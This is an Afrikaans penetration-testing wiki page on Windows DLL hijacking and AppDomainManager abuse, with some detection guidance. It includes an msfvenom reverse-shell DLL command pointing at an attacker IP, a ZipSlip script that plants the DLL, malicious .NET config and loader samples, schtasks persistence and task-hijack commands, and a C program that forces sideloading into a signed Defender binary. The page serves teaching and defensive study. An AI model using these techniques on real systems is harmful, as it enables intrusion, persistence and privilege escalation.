# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL-kaping

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

DLL-kaping behels dat ’n vertroude toepassing gemanipuleer word om ’n kwaadwillige DLL te laai. Hierdie term omvat verskeie taktieke soos **DLL-spoofing, -inspuiting en -side-loading**. Dit word hoofsaaklik gebruik vir kode-uitvoering en om volharding te bewerkstellig, en minder dikwels vir voorregte-eskalasie. Hoewel die fokus hier op eskalasie is, bly die metode van kaping dieselfde, ongeag die doelwit.

### <span class="translation-source-anchor" id="common-techniques"></span>Algemene tegnieke

Verskeie metodes word vir DLL-kaping gebruik, en elkeen se doeltreffendheid hang af van die toepassing se DLL-laaistrategie:<sup>[[4]](#references)</sup>

1. **DLL-vervanging**: Vervang ’n egte DLL met ’n kwaadwillige een, en gebruik opsioneel DLL-proxying om die oorspronklike DLL se funksionaliteit te behou.
2. **Kaping van DLL-soekvolgorde**: Plaas die kwaadwillige DLL in ’n soekpad wat voor die wettige DLL kom, en buit die toepassing se soekpatroon uit.
3. **Spook-DLL-kaping**: Skep ’n kwaadwillige DLL wat ’n toepassing sal laai omdat dit dink dit is ’n vereiste DLL wat nie bestaan nie.
4. **DLL-herleiding**: Verander soekparameters soos `%PATH%` of `.exe.manifest` / `.exe.local`-lêers om die toepassing na die kwaadwillige DLL te lei.
5. **WinSxS-DLL-vervanging**: Vervang die wettige DLL met ’n kwaadwillige eweknie in die WinSxS-gids, ’n metode wat dikwels met DLL-side-loading geassosieer word.
6. **Kaping van DLL met relatiewe pad**: Plaas die kwaadwillige DLL in ’n gebruikersbeheerde gids saam met die gekopieerde toepassing; dit lyk soos Binary Proxy Execution-tegnieke.

’n Toepassing kan ook sy **eie DLL-laaier** implementeer. ’n Bevoorregte proses kan ’n kindgids soos `Libraries` of `Plugins` enumereer en ’n gekose DLL aan ’n hulptoepassing deurgee, onafhanklik van die normale Windows-DLL-soekvolgorde. As ’n ander rekening lêers in daardie presiese gids kan skep, beskou dit as ’n leidraad vir verdere ondersoek: bevestig die prosesidentiteit, die gids se effektiewe ACL, die lêerkeusereël en ’n bereikbare laaibewerking. ’n Skryfbare gids langs ’n uitvoerbare lêer bewys nie dat die proses DLL’s daarvandaan laai nie.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>PE-inplanting van invoere ná installasie

Klassieke side-loading laat die vertroude PE onveranderd en slaag daarin om DLL-naamresolusie te beïnvloed. **Import grafting** wysig eerder ’n PE wat reeds deur die vertroude program gelaai is. Die aanvaller voeg ’n invoerbeskrywer en gepaardgaande opsoek-/IAT-inskrywings vir ’n DLL onder die aanvaller se beheer by. Wanneer Windows daardie afhanklikheid rekursief oplos, karteer dit die bygevoegde DLL en voer die DLL se inisialiseringskode binne die andersins wettige proses uit. Dit is ’n PE-wysiging op skyf, nie dieselfde bewerking as om ’n lewendige IAT-funksiewyser tydens looptyd met ’n hook te vervang nie.<sup>[[31]](#references)[[32]](#references)</sup>

Die gewysigde PE kan ’n tussenganger-DLL van ’n verskaffer wees, eerder as die uitvoerbare lêer wat deur die gebruiker of Taakskeduleerder geloods word. ’n Herbruikbare ketting is:<sup>[[32]](#references)</sup>

1. Kopieer die wettige uitvoerbare lêer en sy afhanklikhede na ’n gids onder die aanvaller se beheer.
2. Pleister een afhanklikheid se invoerstrukture sodat hulle na die kwaadwillige DLL verwys, terwyl die afhanklikheid se verwagte uitvoere en normale gedrag behoue bly.
3. Stel ’n outomatiese uitvoering of geskeduleerde taak op om die wettige uitvoerbare lêer te begin. Die laaier karteer die gewysigde afhanklikheid en daarna die nuut ingevoerde DLL. Sien [Voorregte-eskalasie met Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) vir taakopsporing.
4. Hou duur bewerkings uit `DllMain`; die waargenome laaier het ’n werkertou geskep en die gefaseerde dekripsie daar voortgesit.

Dit verskil van ’n verskafferkant-kettingaanval wanneer die verskaffer se pakket skoon is en die invoerwysiging ná installasie plaasvind. Triageer elke module in die gefaseerde gids, nie net die gasheer-EXE nie: vergelyk die afhanklikhede se invoerlyste en hashes met dié van ’n installasie waarvan bekend is dat dit goed is, verifieer handtekeninge en ondersoek verskafferbinaries wat vanaf onverwagte skryfbare liggings soos `C:\ProgramData` geloods word. ’n Geskeduleerde taak wat na ’n gekopieerde omvalverslaggewer of opdateringsprogram in so ’n gids wys, is ’n besonder nuttige aanknopingspunt.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager-kaping (`<exe>.config` + aanvaller-samestelling)

Klassieke DLL-side-loading is nie die enigste manier om ’n vertroude **.NET Framework**-proses aanvallerkode te laat laai nie. As die teikenuitvoerbare lêer ’n **bestuurde** toepassing is, raadpleeg die CLR ook ’n **toepassingskonfigurasielêer** wat na die uitvoerbare lêer vernoem is (byvoorbeeld `Setup.exe.config`). Daardie lêer kan ’n pasgemaakte **AppDomainManager** definieer. As die konfigurasie na ’n samestelling onder die aanvaller se beheer wys wat langs die EXE geplaas is, laai die CLR dit **voordat die toepassing se normale kodepad begin** en voer dit binne die vertroude proses uit.<sup>[[24]](#references)</sup>

Volgens Microsoft se .NET Framework-konfigurasieskema moet beide `<appDomainManagerAssembly>` en `<appDomainManagerType>` teenwoordig wees om die pasgemaakte bestuurder te gebruik.<sup>[[16]](#references)[[17]](#references)</sup>

Minimale konfigurasie:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimale bestuurder:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktiese notas:
- Hierdie tegniek is **spesifiek vir .NET Framework**. Dit maak staat op CLR-konfigurasie-ontleding, nie op die Win32 DLL-soekvolgorde nie.
- Die gasheer moet werklik ’n **bestuurde EXE** wees. Vinnige triage: `sigcheck -m target.exe`, `corflags target.exe`, of kyk vir die **CLR Runtime Header** in PE-metadata.
- Die konfigurasielêernaam moet presies met die uitvoerbare lêer se naam ooreenstem (`<binary>.config`) en is gewoonlik **langs die EXE** geleë.
- Dit is nuttig met **ondertekende Microsoft-/verskaffer-binaries**, omdat die vertroude EXE onaangeraak bly terwyl die kwaadwillige bestuurde assembly binne die proses uitgevoer word.
- As jy reeds ’n skryfbare installeerder-/opdateringsgids het, kan AppDomainManager-kaping as die **eerste stadium** gebruik word, gevolg deur klassieke DLL-sideloading of reflektiewe laai vir latere stadiums.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Ondertekende AppDomainManager-tipe as ’n konfigurasielêer-gadget

Die gewone AppDomainManager-konfigurasiekaping hierbo verwys na ’n aanvaller se assembly. ’n Ander .NET Framework-roete gebruik ’n **ondertekende assembly**, wat langs die gasheer gestasioneer is of andersins opgelos kan word, waarvan die bestuurdertipe data in ’n sidecar-lêer lees wat deur die aanvaller beheer word. Die aanvaller het steeds beheer nodig oor die bestuurde gasheer se aangrensende `.exe.config` en die sekondêre lêers; ’n handtekening op die geselekteerde assembly maak nie die konfigurasie-invoer daarvan veilig nie. Die konfigurasiemeganisme is gevestigde AppDomainManager-gedrag, terwyl die ondertekende-tipe-kettingskakeling hieronder in die NetamLoader-ontleding waargeneem is.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In daardie ketting kies die konfigurasie `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` uit `Microsoft.HostIntegration.Connectors`. Tydens initialisering soek dit na `fabric.config` in die toepassingsgids. ’n `customType`-inskrywing noem `System.Resources.ResXResourceSet` en verskaf `Resources.resx` as sy konstrukt argument, wat ’n hulpbronontleder bereik sonder om ’n aanvaller-geboude bestuurder-DLL saam te lewer. Dit vereis dat die AppFabric-verwante ondertekende assembly en die genoemde raamwerkklasse op die teiken opgelos kan word; dit is nie ’n universele eienskap van enige bestuurde EXE nie.<sup>[[35]](#references)</sup> ’n Gekonfigureerde AppDomainManager vereis ook ’n toepassing met volle vertroue; anders gooi die CLR `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Die `Resources.resx`-inhoud is die deserialiseringsink, nie bloot ’n datalêer nie; sien [RESX to BinaryFormatter and XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). In die gerapporteerde stadium het die XAML-laaier ook sy AES-sleutel afgelei van die SHA-256-hash van die **kleinletterweergawe van die volledige gasheeropdragreël** en die eerste 16 grepe van die gedekodeerde blob as sy IV gebruik. As die lêers met ’n ander opdragreël herhaal word, misluk dekripsie dus voordat die volgende XAML gelaai word.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager as ’n aflaaier + beginprogram vir ’n geskeduleerde taak

’n Praktiese indringingspatroon is om die betroubare bestuurde EXE met beide ’n kwaadwillige `*.config` en ’n kwaadwillige AppDomainManager DLL te kombineer wat slegs as ’n **klein beginprogram** optree:<sup>[[25]](#references)</sup>

1. Gebruiker begin ’n ondertekende .NET-installeerder of -opdateringsprogram vanaf ’n geloofwaardige ligging soos `%USERPROFILE%\Downloads`.
2. Die aangrensende konfigurasielêer veroorsaak dat die CLR die aanvaller se samestelling laai **voordat** die wettige toepassingslogika begin.
3. Die kwaadwillige bestuurder voer ’n **padhek** uit (byvoorbeeld, gaan slegs voort as die gasheer-EXE vanaf `Downloads` loop, en laat die tweede stadium slegs vanaf `%LOCALAPPDATA%` loop).
4. As die kontrole slaag, laai dit die werklike loonvrag af na ’n pad wat deur die gebruiker geskryf kan word, soos `%LOCALAPPDATA%\PerfWatson2.exe`, en stel dit volharding in met ’n geskeduleerde taak.

Waarom hierdie variant belangrik is:
- Die ondertekende gasheer-EXE bly onveranderd, dus kan triage wat slegs die hoofbinêr se hash nagaan, die kompromittering miskyk.
- Eenvoudige **padgebaseerde anti-analise** is algemeen: om die ZIP/EXE/DLL-trio na Desktop, Temp of ’n sandkaspad te skuif, kan die ketting doelbewus breek.
- Die eerste-stadium-AppDomainManager-DLL kan klein en onopvallend bly terwyl die werklike inplanting later afgelaai word.

Minimale voorbeeld van volharding wat dikwels met hierdie patroon gesien word:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Aantekeninge:
- ` /rl highest` beteken **hoogste beskikbare** vir daardie gebruiker/sessie; dit is nie op sigself ’n gewaarborgde SYSTEM-eskalasie nie.
- Hierdie tegniek word dikwels beter gekategoriseer as **uitvoering/volharding via misbruik van .NET-konfigurasie** as klassieke kaping van die DLL-soekvolgorde weens ’n ontbrekende DLL, hoewel operateurs albei dikwels aan mekaar koppel.

Opsporingsaanwysers:
- Ondertekende .NET-uitvoerbare lêers wat vanaf **ZIP-onttrekkingspaaie**, `Downloads`, `%TEMP%` of ander gebruiker-skryfbare vouers geloods word, met ’n **saamgeplaaste** `<exe>.config`.
- Nuwe geskeduleerde take waarvan die aksie na `%LOCALAPPDATA%`, `%APPDATA%` of `Downloads` wys en waarvan die name dié van blaaier-/verskafferopdateerders naboots.
- Kortstondige bestuurde bootstrap-prosesse wat onmiddellik nog ’n EXE aflaai en daarna `schtasks.exe` laat loop.
- Monsters wat vroegtijdig afsluit tensy die uitvoerbare lêer se pad met ’n verwagte gebruikersprofielgids ooreenstem.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Kaping van ’n bestaande geskeduleerde taak om die sideload-ketting weer te laat loop

Moenie vir volharding net soek na **die skep van ’n nuwe taak** nie. Sommige indringingsgroepe wag totdat ’n wettige installeerder ’n **gewone opdateertaak** skep en **skryf dan die taakaksie oor** sodat die bestaande naam, outeur en sneller vir verdedigers bekend bly.

Herbruikbare werkvloei:
1. Installeer/voer die wettige sagteware uit en identifiseer die taak wat dit gewoonlik skep.
2. Voer die taak se XML uit en teken die huidige `<Exec><Command>` / `<Arguments>`-waardes aan.<sup>[[23]](#references)</sup>
3. Vervang slegs die aksie sodat die taak jou **vertroude gasheer-EXE** vanaf ’n gebruiker-skryfbare stasgids begin, waarna dit die werklike loonvrag sylaai of met AppDomain laai.
4. Registreer dieselfde taaknaam weer in plaas daarvan om ’n nuwe, opvallende volhardingsartefak te skep.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Waarom dit moeiliker is om op te spoor:
- Die taaknaam kan steeds legitiem lyk (byvoorbeeld soos dié van ’n verskaffer se opdateerder).
- Die **Taakskeduleerder-diens** begin dit, so ouer-/voorouerprosesvalidering sien dikwels die verwagte skeduleringsketting in plaas van `explorer.exe`.
- DFIR-spanne wat net na **nuwe taakname** soek, kan ’n taak miskyk waarvan die registrasie reeds bestaan het, maar waarvan die aksie nou na `%LOCALAPPDATA%`, `%APPDATA%` of ’n ander aanvallerbeheerde pad wys.

Vinnige soekwenke:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Vergelyk `C:\Windows\System32\Tasks\*` XML en `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*`-metadata met ’n basislyn.
- Genereer ’n waarskuwing wanneer ’n **opdateerdertaak wat soos dié van ’n verskaffer lyk** vanuit **skryfbare gebruiker-gidse** loop of ’n .NET EXE met ’n langsame `*.config`-lêer begin.

> [!TIP]
> Vir ’n stap-vir-stap-ketting wat HTML-stadiëring, AES-CTR-konfigurasies en .NET-inplantings bo-op DLL-sideloading stapel, kyk na die werkvloei hieronder.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Koppel ’n sygelaaide stadium aan die diens se opdragreël

’n Sygelaaide DLL kan meer vereis as net die verwagte gasheer-EXE en DLL-naam. Mandiant het ’n laaier beskryf wat die dekripsie van die loonvrag aan ’n opdragreëlargument en die naam van sy gasheeruitvoerbare lêer koppel.<sup>[[33]](#references)</sup> In ’n latere diensgesteunde ketting het ’n gekopieerde, legitieme gasheer ’n langsame `mscoree.dll` gelaai, wat `LockClrVersion` uitgevoer het en sy ingebedde stadium eers gedekripteer het nadat ’n AES-128-sleutel uit die diensargument en die basisnaam van die gasheeruitvoerbare lêer afgelei is. Elke invoer is tot 16 grepe afgekap of met NUL-grepe opgevul; die sleutel is grepegewys bereken as `argument XOR embedded_key XOR executable_basename`, waarna die loonvrag met AES-CBC sonder opvulling gedekripteer is. Deur die gasheer te hernoem of dit sonder die verwagte argument te begin, verander die sleutel en verhoed dit dat hierdie stadium gedekripteer word, selfs al laai die DLL steeds. Behou die presiese opdragreëlargument en basisnaam wanneer jy hierdie variant reproduseer of ontleed.<sup>[[34]](#references)</sup>

Dit is ’n **loonvraghek wat bo-op gewone DLL-sideloading geplaas word**, nie ’n nuwe DLL-soekordereël of op sigself ’n primitief vir voorregte-eskalasie nie. Die diens se sekuriteitskonteks bepaal die gevolglike voorregvlak. Die [GitHub-kwessie-/lêer-C2-werkvloei](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) dokumenteer die latere vervoer afsonderlik.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Vind ontbrekende DLL’s

Die algemeenste manier om ontbrekende DLL’s binne ’n stelsel te vind, is om [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) van sysinternals te laat loop en die **volgende 2 filters** **in te stel**:

![Algemene tegnieke - Vind ontbrekende DLL’s: Die algemeenste manier om ontbrekende DLL’s binne ’n stelsel te vind, is om procmon van sysinternals te laat loop en die volgende 2 filters in te stel](<../../../images/image (961).png>)

![Algemene tegnieke - Vind ontbrekende DLL’s: Die algemeenste manier om ontbrekende DLL’s binne ’n stelsel te vind, is om procmon van sysinternals te laat loop en die volgende 2 filters in te stel](<../../../images/image (230).png>)

en net die **Lêerstelselaktiwiteit** te wys:

![Algemene tegnieke - Vind ontbrekende DLL’s: en wys net die Lêerstelselaktiwiteit](<../../../images/image (153).png>)

As jy **in die algemeen na ontbrekende DLL’s** soek, **laat** jy dit vir ’n paar **sekondes** loop.\
As jy **na ’n ontbrekende DLL binne ’n spesifieke uitvoerbare lêer** soek, stel ’n ander filter in, soos **"Process Name" "contains" `<exec name>`**, voer dit uit en hou op om gebeurtenisse vas te lê.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Ontginning van ontbrekende DLL’s

Om voorregte te eskaleer, soek ’n **DLL wat ’n bevoorregte proses probeer laai** vanaf ’n ligging waarheen jy kan skryf. Dit kan gebeur wanneer jy beheer het oor ’n gids waarna eerste gesoek word, vóór die gids wat die legitieme DLL bevat, of wanneer die aangevraagde DLL nie bestaan nie en jy na een van die gidse waarna gesoek word, kan skryf.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL-soekvolgorde

**In die** [**Microsoft-dokumentasie**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **kan jy uitvind hoe die DLL’s spesifiek gelaai word.**

**Windows-toepassings** soek na DLL’s deur ’n stel **vooraf gedefinieerde soekpaaie** te volg en ’n bepaalde volgorde te handhaaf. DLL-kaping vind plaas wanneer ’n kwaadwillige DLL strategies in een van hierdie gidse geplaas word, sodat dit voor die egte DLL gelaai word. Om dit te voorkom, moet die toepassing absolute paaie gebruik wanneer daar na die DLL’s wat dit benodig, verwys word.

Hieronder kan jy die **DLL-soekvolgorde op 32-bis**-stelsels sien:

1. Die gids waaruit die toepassing gelaai is.
2. Die stelselgids. Gebruik die [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya)-funksie om die pad na hierdie gids te kry.(_C:\Windows\System32_)
3. Die 16-bis-stelselgids. Daar is geen funksie wat die pad na hierdie gids verkry nie, maar daar word wel daarin gesoek. (_C:\Windows\System_)
4. Die Windows-gids. Gebruik die [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya)-funksie om die pad na hierdie gids te kry.
   1. (_C:\Windows_)
5. Die huidige gids.
6. Die gidse wat in die PATH-omgewingsveranderlike gelys word. Let daarop dat dit nie die pad per toepassing insluit wat deur die **App Paths**-registersleutel gespesifiseer word nie. Die **App Paths**-sleutel word nie gebruik wanneer die DLL-soekpad bereken word nie.

Dit is die **standaard**-soekvolgorde met **SafeDllSearchMode** geaktiveer. Wanneer dit gedeaktiveer is, skuif die huidige gids na die tweede plek. Om hierdie funksie te deaktiveer, skep die registerwaarde **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** en stel dit op 0 (dit is by verstek geaktiveer).

As die [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa)-funksie met **LOAD_WITH_ALTERED_SEARCH_PATH** geroep word, begin die soektog in die gids van die uitvoerbare module wat **LoadLibraryEx** laai.

Laastens kan ’n DLL met ’n absolute pad eerder as met ’n naam gelaai word. In daardie geval soek Windows net op daardie pad na die DLL self; afhanklikhede wat met ’n naam aangevra word, volg steeds die toepaslike soekvolgorde.

Daar is ander maniere om die soekvolgorde te verander, maar ek gaan dit nie hier verduidelik nie.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Koppel ’n arbitrêre lêerskryf aan ’n kaping van ’n ontbrekende DLL

**Verwante tegniek:** [wissel van monteerpunt, beheer deur ’n oplock, teen bevoorregte remediëring](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Gebruik **ProcMon**-filters (`Process Name` = teiken-EXE, `Path` eindig met `.dll`, `Result` = `NAME NOT FOUND`) om DLL-name in te samel waarna die proses soek, maar wat dit nie kan vind nie.<sup>[[14]](#references)</sup>
2. As die binêre lêer volgens ’n **skedule/diens** loop, sal ’n DLL met een van daardie name wat in die **toepassingsgids** geplaas word (soekvolgorde-inskrywing #1), tydens die volgende uitvoering gelaai word. In een .NET-skandeerdergeval het die proses na `hostfxr.dll` in `C:\samples\app\` gesoek voordat dit die werklike kopie vanaf `C:\Program Files\dotnet\fxr\...` gelaai het.
3. Bou ’n loonvrag-DLL (bv. ’n omgekeerde dop) met enige uitvoer: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. As jou primitief ’n **arbitrêre skryfbewerking in ZipSlip-styl** is, skep ’n ZIP waarvan die inskrywing uit die onttrekkingsgids ontsnap, sodat die DLL in die toepassingsgids beland:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Lewer die argief af by die gemonitorde inkassie/deel; wanneer die geskeduleerde taak die proses weer begin, laai dit die kwaadwillige DLL en voer jou kode as die diensrekening uit.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Konfigurasiegedrewe plasing in ’n DLL-sylaaigids

’n **Batekonfigurasie** wat op afstand opgehaal word, en nie net ’n uitvoerbare opdateringsmanifes nie, kan bepaal waar ’n kliënt afgelaaide lêers stoor. In geaffekteerde Windows Sogou Input Method-vrystellings voor 16.10 het `SGTool.exe --appid=scdreg -update` konfigurasie vir ikone van handelsmerkwoordeboeke oor HTTP opgehaal. Die antwoord het AES-256-CBC gebruik met ’n sleutel en IV wat in `SGTool.exe` ingebed was, dus het enkripsie nie die bediener geverifieer nie. ’n Aanvaller wat DNS-resolusie of die HTTP-antwoord beheer, kon ’n vervangende, geënkripteerde konfigurasie verskaf. Die aflaai-URL’s, ooreenstemmende `md5`-waardes en `icon`-bestemmingsvelde kon saam verander word; die kontrolesom het die aanvaller se gekose lêers gevalideer, nie hul oorsprong by die verskaffer nie.<sup>[[36]](#references)</sup>

Volg die **konfigurasieveld → gestoorde lêer → uitvoeringssneller**. In hierdie geval het die vervalste ikooninskrywings ’n getekende uitvoerbare lêer as `\SogouInput\Components\SogouComMgr.exe` en ’n DLL as `\SogouInput\Components\libcef.dll` gestoor. ’n Latere komponentinstallasie of -laai het die vervangde bestuurder geloods, wat die aangrensende DLL gelaai het. Alternatiewelik kon die wettige bestuurder die opgevoerde hulpprogramuitvoerbare lêer uit ’n weergawenommeringsgids `\Components\biz_center\<version_number>\` loods wanneer dit `-invoke BizCenterComBundle BizCenterCom` verwerk; die hulpprogram het toe die aangrensende DLL gesylaai. Hierdie roetes kan nie gelyktydig gebruik word nie: die eerste vervang die bestuurder wat vir die tweede nodig is. Albei kan die toepassing ontwrig, en ’n nuwe komponentweergawe kan die opgevoerde weergawenommeringsgids omseil. Uitvoering vind in die konteks van die komponent plaas, nie vanselfsprekend met verhoogde voorregte nie. Raadpleeg [kapingsaanval op die outo-opdateringsmeganisme](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system) vir die verwante grens tussen ongeverifieerde metadata en kontrolesomme.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Dwing sylaai af via RTL_USER_PROCESS_PARAMETERS.DllPath

’n Gevorderde manier om die DLL-soekpad van ’n nuutgeskepte proses deterministies te beïnvloed, is om die DllPath-veld in RTL_USER_PROCESS_PARAMETERS te stel wanneer die proses met ntdll se inheemse API’s geskep word. Deur hier ’n gids te verskaf wat deur ’n aanvaller beheer word, kan ’n teikenproses wat ’n ingevoerde DLL volgens naam oplos (geen absolute pad nie en sonder die veilige laaivlae), gedwing word om ’n kwaadwillige DLL uit daardie gids te laai.

Kernidee
- Bou die prosesparameters met RtlCreateProcessParametersEx en verskaf ’n pasgemaakte DllPath wat na jou beheerde vouer wys (bv. die gids waar jou dropper/unpacker geleë is).
- Skep die proses met RtlCreateUserProcess. Wanneer die teikenbinêre lêer ’n DLL volgens naam oplos, sal die laaier hierdie verskafte DllPath tydens resolusie raadpleeg, wat betroubare sylaai moontlik maak selfs wanneer die kwaadwillige DLL nie in dieselfde gids as die teiken-EXE geleë is nie.

Notas/beperkings
- Dit raak die kindproses wat geskep word; dit verskil van SetDllDirectory, wat slegs die huidige proses raak.
- Die teiken moet ’n DLL volgens naam invoer of LoadLibrary daarop toepas (geen absolute pad nie, en nie LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories gebruik nie).
- KnownDLLs en hardgekodeerde absolute paaie kan nie gekaap word nie. Deurverwysde uitvoere en SxS kan die voorrang verander.

Minimale C-voorbeeld (ntdll, wye stringe, vereenvoudigde fouthantering):

<details>
<summary>Volledige C-voorbeeld: dwing DLL-sylaai af via RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Voorbeeld van operasionele gebruik
- Plaas ’n kwaadwillige xmllite.dll (wat die vereiste funksies uitvoer of as instaanbediener na die werklike een optree) in jou DllPath-gids.
- Begin ’n ondertekende binêre lêer waarvan dit bekend is dat dit xmllite.dll op grond van die naam met behulp van die bogenoemde tegniek opsoek. Die laaier los die invoer op via die verskafde DllPath en laai jou DLL sywaarts.

